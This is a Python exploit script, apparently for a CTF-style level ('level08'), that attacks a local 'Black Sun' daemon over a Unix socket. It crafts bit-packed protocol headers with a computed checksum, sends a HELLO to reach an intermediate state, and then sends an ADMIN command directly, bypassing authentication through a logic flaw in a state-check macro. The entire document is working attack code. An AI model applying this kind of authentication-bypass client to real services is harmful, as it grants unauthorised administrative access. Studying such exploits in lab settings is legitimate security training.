#!/usr/bin/env python3
"""
level08 exploit client for Black Sun daemon (/run/blacksun/blacksun.sock)
Exploits a state machine logic flaw in CHECK_STATE macro to bypass authentication.
"""

import socket
import struct
import sys

SOCK_PATH = "/run/blacksun/blacksun.sock"

def compute_checksum(payload: bytes) -> int:
    acc = 0
    for i, b in enumerate(payload):
        acc ^= (b ^ (i & 0xFF))
    return acc & 0xFFFF

def build_header(version: int, state: int, cmd: int, length: int, checksum: int) -> bytes:
    # Bitfield: version:3, state:2, cmd:3
    b0 = (version & 7) | ((state & 3) << 3) | ((cmd & 7) << 5)
    # Header format: uint8_t b0, uint32_t length, uint16_t checksum, uint8_t pad (8 bytes total)
    return struct.pack("<BIHB", b0, length, checksum, 0)

def main():
    s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
    try:
        s.connect(SOCK_PATH)
    except Exception as e:
        print(f"[-] Failed to connect to {SOCK_PATH}: {e}", file=sys.stderr)
        sys.exit(1)

    # 1. Send CMD_HELLO (cmd=0, magic=0xDEAD) to transition connection state from STATE_INIT to STATE_AUTH
    payload_hello = struct.pack("<H", 0xDEAD)
    chk_hello = compute_checksum(payload_hello)
    hdr_hello = build_header(version=1, state=0, cmd=0, length=len(payload_hello), checksum=chk_hello)

    s.sendall(hdr_hello + payload_hello)
    resp_hello = s.recv(1024).decode("utf-8", errors="replace").strip()
    print(f"[+] HELLO Response: {resp_hello}")

    # 2. Exploit CHECK_STATE flaw: ((required == STATE_ADMIN) ? (ctx->state >= STATE_AUTH) : ...)
    # Send CMD_ADMIN (cmd=2) directly without CMD_AUTH
    hdr_admin = build_header(version=1, state=1, cmd=2, length=0, checksum=0)
    s.sendall(hdr_admin)

    resp_admin = s.recv(1024).decode("utf-8", errors="replace").strip()
    print(f"[+] ADMIN Response:\n{resp_admin}")
    s.close()

if __name__ == "__main__":
    main()
